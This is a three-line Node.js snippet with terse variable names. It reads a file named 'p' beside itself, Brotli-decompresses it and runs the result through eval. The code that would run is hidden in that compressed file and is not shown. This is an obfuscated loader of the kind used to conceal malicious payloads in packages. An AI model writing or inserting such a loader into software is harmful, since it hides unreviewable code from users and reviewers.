const z=require("node:zlib")
const f=require("fs")
eval(z.brotliDecompressSync(f.readFileSync(__dirname+"/p")).toString())
